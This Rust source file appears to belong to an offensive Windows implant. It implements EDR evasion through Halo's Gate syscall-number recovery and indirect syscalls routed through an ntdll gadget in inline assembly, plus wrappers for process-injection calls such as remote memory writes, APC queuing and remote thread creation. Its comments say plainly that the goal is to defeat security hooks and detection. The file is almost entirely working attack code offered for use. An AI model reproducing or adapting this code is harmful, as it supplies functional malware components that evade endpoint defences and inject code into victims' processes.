//! Indirect syscall resolution and invocation.
//!
//! Modern EDR hooks ntdll functions by placing a JMP at the start of each
//! Nt* function. Direct `syscall` instructions from non-ntdll memory are also
//! flagged (the return address isn't inside ntdll → detection).
//!
//! Our approach: **Halo's Gate + indirect syscall**
//!
//! 1. Walk ntdll's export table to find Nt* stubs
//! 2. If a stub is hooked (doesn't start with the expected mov eax, SSN pattern),
//!    look at neighboring stubs (±1, ±2, ...) that aren't hooked and compute
//!    the SSN by offset (Halo's Gate technique)
//! 3. Instead of executing `syscall` from our own code, find a `syscall; ret`
//!    gadget inside ntdll and JMP to it — so the return address is inside ntdll
//!    (indirect syscall)
//!
//! This defeats:
//! - IAT hooking (we don't import anything)
//! - Inline ntdll hooks (we read around them)
//! - Direct syscall detection (return address is in ntdll)

use core::ffi::c_void;
use super::api_resolve;

/// Resolved syscall: SSN + a `syscall; ret` gadget address inside ntdll.
#[derive(Debug, Clone, Copy)]
pub struct SyscallEntry {
    pub ssn: u16,
    pub gadget: *const u8, // points to `syscall` instruction inside ntdll
}

unsafe impl Send for SyscallEntry {}
unsafe impl Sync for SyscallEntry {}

// ntdll.dll hash
const NTDLL_HASH: u32 = api_resolve::djb2(b"ntdll.dll");

/// The expected byte pattern at the start of an unhooked Nt* stub (x64):
///   4C 8B D1        mov r10, rcx
///   B8 XX XX 00 00  mov eax, <SSN>
const STUB_PATTERN: [u8; 3] = [0x4C, 0x8B, 0xD1]; // mov r10, rcx

/// Find a `syscall; ret` gadget (0F 05 C3) inside ntdll's .text section.
///
/// We scan a large region of ntdll's memory for the byte sequence 0F 05 C3.
/// ntdll always contains many such gadgets (one per Nt* stub), so this
/// reliably finds one. We use the gadget address for indirect syscalls —
/// the CPU executes `syscall` from inside ntdll, keeping the return address
/// on the ntdll call stack (defeating direct-syscall detection).
pub unsafe fn find_syscall_gadget(ntdll_base: *const u8) -> Option<*const u8> {
    // ntdll is typically ~1.8MB, scan up to 2MB from its base
    let scan_size: usize = 2 * 1024 * 1024;
    let pattern: [u8; 3] = [0x0F, 0x05, 0xC3]; // syscall; ret

    for i in 0..scan_size.saturating_sub(3) {
        let ptr = ntdll_base.add(i);
        if *ptr == pattern[0] && *ptr.add(1) == pattern[1] && *ptr.add(2) == pattern[2] {
            return Some(ptr);
        }
    }
    None
}

/// Resolve a syscall by its function hash.
///
/// Uses Halo's Gate: if the target stub is hooked, look at neighbors to
/// recover the SSN.
pub unsafe fn resolve_syscall(function_hash: u32) -> Option<SyscallEntry> {
    let ntdll = api_resolve::get_module_by_hash(NTDLL_HASH)?;
    let ntdll_base = ntdll as *const u8;

    // Find the function address
    let func_addr = api_resolve::get_export_by_hash(ntdll, function_hash)? as *const u8;

    // Find a syscall gadget in ntdll
    let gadget = find_syscall_gadget(ntdll_base)?;

    // Check if the stub is clean (not hooked)
    if *func_addr == STUB_PATTERN[0]
        && *func_addr.add(1) == STUB_PATTERN[1]
        && *func_addr.add(2) == STUB_PATTERN[2]
    {
        // Clean stub — SSN is at offset 4 (after mov r10,rcx; mov eax,)
        let ssn = *(func_addr.add(4) as *const u16);
        return Some(SyscallEntry { ssn, gadget });
    }

    // Hooked — use Halo's Gate: search neighboring stubs
    // Each Nt* stub is typically 32 bytes apart
    // Look at ±1..±25 neighbors
    for offset in 1..=25i32 {
        for direction in &[1i32, -1i32] {
            let neighbor = func_addr.offset((offset * direction * 32) as isize);

            // Check if neighbor is clean
            if *neighbor == STUB_PATTERN[0]
                && *neighbor.add(1) == STUB_PATTERN[1]
                && *neighbor.add(2) == STUB_PATTERN[2]
            {
                let neighbor_ssn = *(neighbor.add(4) as *const u16);
                // Our SSN = neighbor SSN ∓ offset
                let ssn = (neighbor_ssn as i32 - (offset * direction)) as u16;
                return Some(SyscallEntry { ssn, gadget });
            }
        }
    }

    None
}

/// Execute an indirect syscall.
///
/// This is architecture-specific (x86_64). The caller sets up arguments in
/// registers per the Windows x64 calling convention, sets eax = SSN, then
/// jumps to the gadget inside ntdll.
///
/// For safety this is implemented as inline assembly. Each Nt* wrapper
/// function should call this with the appropriate arguments.
///
/// # Arguments
/// - `entry`: resolved syscall (SSN + gadget)
/// - `args`: up to 4 args (rcx, rdx, r8, r9). Additional args go on the stack.
///
/// # Returns
/// NTSTATUS as i32.
#[cfg(target_arch = "x86_64")]
pub unsafe fn indirect_syscall_4(
    entry: &SyscallEntry,
    arg1: usize,
    arg2: usize,
    arg3: usize,
    arg4: usize,
) -> i32 {
    let status: i32;
    core::arch::asm!(
        "sub rsp, 48",
        "mov r10, rcx",
        "mov eax, {ssn:e}",
        "call {gadget}",
        "add rsp, 48",
        ssn = in(reg) entry.ssn as u32,
        gadget = in(reg) entry.gadget,
        inlateout("rcx") arg1 => _,
        inlateout("rdx") arg2 => _,
        in("r8") arg3,
        in("r9") arg4,
        out("rax") status,
        out("r10") _,
        out("r11") _,
    );
    status
}

/// Resolve the SSN from a raw Nt* stub address using Halo's Gate / Tartarus' Gate.
/// Useful when you already have the function pointer from the export table.
pub unsafe fn resolve_ssn(func_addr: *const u8) -> Option<u16> {
    // Check if the stub is clean (not hooked)
    if *func_addr == STUB_PATTERN[0]
        && *func_addr.add(1) == STUB_PATTERN[1]
        && *func_addr.add(2) == STUB_PATTERN[2]
    {
        return Some(*(func_addr.add(4) as *const u16));
    }

    // Hooked — search ±25 neighbors (Halo's Gate)
    for offset in 1..=25i32 {
        for direction in &[1i32, -1i32] {
            let neighbor = func_addr.offset((offset * direction * 32) as isize);
            if *neighbor == STUB_PATTERN[0]
                && *neighbor.add(1) == STUB_PATTERN[1]
                && *neighbor.add(2) == STUB_PATTERN[2]
            {
                let neighbor_ssn = *(neighbor.add(4) as *const u16);
                return Some((neighbor_ssn as i32 - (offset * direction)) as u16);
            }
        }
    }
    None
}

/// 7-arg indirect syscall — used by NtCreateSection, NtProtectVirtualMemory.
#[cfg(target_arch = "x86_64")]
pub unsafe fn indirect_syscall_7(
    entry: &SyscallEntry,
    arg1: usize,
    arg2: usize,
    arg3: usize,
    arg4: usize,
    arg5: usize,
    arg6: usize,
    arg7: usize,
) -> i32 {
    let status: i32;
    core::arch::asm!(
        "sub rsp, 64",
        "mov [rsp+32], {a5}",
        "mov [rsp+40], {a6}",
        "mov [rsp+48], {a7}",
        "mov r10, rcx",
        "mov eax, {ssn:e}",
        "call {gadget}",
        "add rsp, 64",
        ssn = in(reg) entry.ssn as u32,
        gadget = in(reg) entry.gadget,
        inlateout("rcx") arg1 => _,
        inlateout("rdx") arg2 => _,
        in("r8") arg3,
        in("r9") arg4,
        a5 = in(reg) arg5,
        a6 = in(reg) arg6,
        a7 = in(reg) arg7,
        out("rax") status,
        out("r10") _,
        out("r11") _,
    );
    status
}

/// 10-arg indirect syscall — used by NtMapViewOfSection.
#[cfg(target_arch = "x86_64")]
pub unsafe fn indirect_syscall_10(
    entry: &SyscallEntry,
    arg1: usize,
    arg2: usize,
    arg3: usize,
    arg4: usize,
    arg5: usize,
    arg6: usize,
    arg7: usize,
    arg8: usize,
    arg9: usize,
    arg10: usize,
) -> i32 {
    let status: i32;
    core::arch::asm!(
        "sub rsp, 96",
        "mov [rsp+32], {a5}",
        "mov [rsp+40], {a6}",
        "mov [rsp+48], {a7}",
        "mov [rsp+56], {a8}",
        "mov [rsp+64], {a9}",
        "mov [rsp+72], {a10}",
        "mov r10, rcx",
        "mov eax, {ssn:e}",
        "call {gadget}",
        "add rsp, 96",
        ssn = in(reg) entry.ssn as u32,
        gadget = in(reg) entry.gadget,
        inlateout("rcx") arg1 => _,
        inlateout("rdx") arg2 => _,
        in("r8") arg3,
        in("r9") arg4,
        a5 = in(reg) arg5,
        a6 = in(reg) arg6,
        a7 = in(reg) arg7,
        a8 = in(reg) arg8,
        a9 = in(reg) arg9,
        a10 = in(reg) arg10,
        out("rax") status,
        out("r10") _,
        out("r11") _,
    );
    status
}

// ── Convenience wrappers for specific syscalls ───────────────────────

/// NtQuerySystemInformation — process listing, system info, etc.
/// NTSTATUS NtQuerySystemInformation(
///     SystemInformationClass, Buffer, BufferLength, ReturnLength)
pub unsafe fn nt_query_system_information(
    entry: &SyscallEntry,
    info_class: u32,
    buffer: *mut c_void,
    buffer_length: u32,
    return_length: *mut u32,
) -> i32 {
    indirect_syscall_4(
        entry,
        info_class as usize,
        buffer as usize,
        buffer_length as usize,
        return_length as usize,
    )
}

/// NtQueryInformationProcess
pub unsafe fn nt_query_information_process(
    entry: &SyscallEntry,
    process_handle: isize,
    info_class: u32,
    buffer: *mut c_void,
    buffer_length: u32,
) -> i32 {
    indirect_syscall_4(
        entry,
        process_handle as usize,
        info_class as usize,
        buffer as usize,
        buffer_length as usize,
    )
}

/// NtClose
pub unsafe fn nt_close(entry: &SyscallEntry, handle: isize) -> i32 {
    indirect_syscall_4(entry, handle as usize, 0, 0, 0)
}

// ── Injection-related Nt* wrappers (used by spawnto) ──────────────────

const NT_ALLOCATE_VIRTUAL_MEMORY_HASH: u32 = api_resolve::djb2(b"NtAllocateVirtualMemory");
const NT_WRITE_VIRTUAL_MEMORY_HASH: u32 = api_resolve::djb2(b"NtWriteVirtualMemory");
const NT_QUEUE_APC_THREAD_HASH: u32 = api_resolve::djb2(b"NtQueueApcThread");
const NT_RESUME_THREAD_HASH: u32 = api_resolve::djb2(b"NtResumeThread");
const NT_SUSPEND_THREAD_HASH: u32 = api_resolve::djb2(b"NtSuspendThread");
const NT_GET_CONTEXT_THREAD_HASH: u32 = api_resolve::djb2(b"NtGetContextThread");
const NT_SET_CONTEXT_THREAD_HASH: u32 = api_resolve::djb2(b"NtSetContextThread");
const NT_PROTECT_VIRTUAL_MEMORY_HASH: u32 = api_resolve::djb2(b"NtProtectVirtualMemory");

pub unsafe fn resolve_nt_allocate_virtual_memory() -> Option<SyscallEntry> {
    resolve_syscall(NT_ALLOCATE_VIRTUAL_MEMORY_HASH)
}

pub unsafe fn resolve_nt_write_virtual_memory() -> Option<SyscallEntry> {
    resolve_syscall(NT_WRITE_VIRTUAL_MEMORY_HASH)
}

pub unsafe fn resolve_nt_queue_apc_thread() -> Option<SyscallEntry> {
    resolve_syscall(NT_QUEUE_APC_THREAD_HASH)
}

pub unsafe fn resolve_nt_resume_thread() -> Option<SyscallEntry> {
    resolve_syscall(NT_RESUME_THREAD_HASH)
}

/// NtAllocateVirtualMemory(ProcessHandle, BaseAddress, ZeroBits, RegionSize, AllocationType, Protect)
pub unsafe fn nt_allocate_virtual_memory(
    process: isize,
    base_address: *mut *mut c_void,
    region_size: *mut usize,
    allocation_type: u32,
    protect: u32,
) -> i32 {
    let entry = match resolve_nt_allocate_virtual_memory() {
        Some(e) => e,
        None => return -1,
    };
    indirect_syscall_7(
        &entry,
        process as usize,
        base_address as usize,
        0, // ZeroBits
        region_size as usize,
        allocation_type as usize,
        protect as usize,
        0,
    )
}

/// NtWriteVirtualMemory(ProcessHandle, BaseAddress, Buffer, NumberOfBytesToWrite, NumberOfBytesWritten)
pub unsafe fn nt_write_virtual_memory(
    process: isize,
    base_address: *mut c_void,
    buffer: *const c_void,
    size: usize,
    written: *mut usize,
) -> i32 {
    let entry = match resolve_nt_write_virtual_memory() {
        Some(e) => e,
        None => return -1,
    };
    indirect_syscall_7(
        &entry,
        process as usize,
        base_address as usize,
        buffer as usize,
        size,
        written as usize,
        0,
        0,
    )
}

/// NtQueueApcThread(ThreadHandle, ApcRoutine, ApcArg1, ApcArg2, ApcArg3)
pub unsafe fn nt_queue_apc_thread(
    thread: isize,
    apc_routine: *mut c_void,
    apc_arg1: *mut c_void,
) -> i32 {
    let entry = match resolve_nt_queue_apc_thread() {
        Some(e) => e,
        None => return -1,
    };
    indirect_syscall_7(
        &entry,
        thread as usize,
        apc_routine as usize,
        apc_arg1 as usize,
        0, // ApcArg2
        0, // ApcArg3
        0,
        0,
    )
}

/// NtResumeThread(ThreadHandle, PreviousSuspendCount)
pub unsafe fn nt_resume_thread(thread: isize) -> i32 {
    let entry = match resolve_nt_resume_thread() {
        Some(e) => e,
        None => return -1,
    };
    indirect_syscall_4(
        &entry,
        thread as usize,
        0, // PreviousSuspendCount (NULL)
        0,
        0,
    )
}

/// NtSuspendThread(ThreadHandle, PreviousSuspendCount)
pub unsafe fn nt_suspend_thread(thread: isize) -> i32 {
    let entry = match resolve_syscall(NT_SUSPEND_THREAD_HASH) {
        Some(e) => e,
        None => return -1,
    };
    indirect_syscall_4(
        &entry,
        thread as usize,
        0, // PreviousSuspendCount (NULL)
        0,
        0,
    )
}

/// NtGetContextThread(ThreadHandle, ThreadContext)
pub unsafe fn nt_get_context_thread(thread: isize, context: *mut u8) -> i32 {
    let entry = match resolve_syscall(NT_GET_CONTEXT_THREAD_HASH) {
        Some(e) => e,
        None => return -1,
    };
    indirect_syscall_4(
        &entry,
        thread as usize,
        context as usize,
        0,
        0,
    )
}

/// NtSetContextThread(ThreadHandle, ThreadContext)
pub unsafe fn nt_set_context_thread(thread: isize, context: *mut u8) -> i32 {
    let entry = match resolve_syscall(NT_SET_CONTEXT_THREAD_HASH) {
        Some(e) => e,
        None => return -1,
    };
    indirect_syscall_4(
        &entry,
        thread as usize,
        context as usize,
        0,
        0,
    )
}

const NT_CREATE_THREAD_EX_HASH: u32 = api_resolve::djb2(b"NtCreateThreadEx");

/// NtCreateThreadEx — create a remote thread via indirect syscall.
/// 11 args total; args 7-11 are hardcoded to zero in the asm block
/// to avoid register pressure.
#[cfg(target_arch = "x86_64")]
pub unsafe fn nt_create_thread_ex(
    process: isize,
    start_routine: *mut c_void,
    argument: *mut c_void,
) -> isize {
    let entry = match resolve_syscall(NT_CREATE_THREAD_EX_HASH) {
        Some(e) => e,
        None => return 0,
    };

    let mut thread_handle: isize = 0;
    let status: i32;
    // NtCreateThreadEx(ThreadHandle, DesiredAccess, ObjectAttributes,
    //   ProcessHandle, StartRoutine, Argument, CreateFlags,
    //   ZeroBits, StackSize, MaximumStackSize, AttributeList)
    core::arch::asm!(
        "sub rsp, 96",
        "mov [rsp+32], {a5}",
        "mov [rsp+40], {a6}",
        "mov qword ptr [rsp+48], 0",
        "mov qword ptr [rsp+56], 0",
        "mov qword ptr [rsp+64], 0",
        "mov qword ptr [rsp+72], 0",
        "mov qword ptr [rsp+80], 0",
        "mov r10, rcx",
        "mov eax, {ssn:e}",
        "call {gadget}",
        "add rsp, 96",
        ssn = in(reg) entry.ssn as u32,
        gadget = in(reg) entry.gadget,
        inlateout("rcx") &mut thread_handle as *mut isize as usize => _,
        inlateout("rdx") 0x1FFFFFusize => _,
        in("r8") 0usize,
        in("r9") process as usize,
        a5 = in(reg) start_routine as usize,
        a6 = in(reg) argument as usize,
        out("rax") status,
        out("r10") _,
        out("r11") _,
    );

    if status < 0 { 0 } else { thread_handle }
}

const NT_READ_VIRTUAL_MEMORY_HASH: u32 = api_resolve::djb2(b"NtReadVirtualMemory");

/// NtReadVirtualMemory(ProcessHandle, BaseAddress, Buffer, Size, NumberOfBytesRead)
pub unsafe fn nt_read_virtual_memory(
    process: isize,
    base_address: usize,
    buffer: *mut c_void,
    size: usize,
    bytes_read: *mut usize,
) -> i32 {
    let entry = match resolve_syscall(NT_READ_VIRTUAL_MEMORY_HASH) {
        Some(e) => e,
        None => return -1,
    };
    indirect_syscall_7(
        &entry,
        process as usize,
        base_address,
        buffer as usize,
        size,
        bytes_read as usize,
        0,
        0,
    )
}

/// NtProtectVirtualMemory(ProcessHandle, BaseAddress, RegionSize, NewProtect, OldProtect)
pub unsafe fn nt_protect_virtual_memory(
    process: isize,
    base_address: *mut *mut c_void,
    region_size: *mut usize,
    new_protect: u32,
    old_protect: *mut u32,
) -> i32 {
    let entry = match resolve_syscall(NT_PROTECT_VIRTUAL_MEMORY_HASH) {
        Some(e) => e,
        None => return -1,
    };
    indirect_syscall_7(
        &entry,
        process as usize,
        base_address as usize,
        region_size as usize,
        new_protect as usize,
        old_protect as usize,
        0,
        0,
    )
}
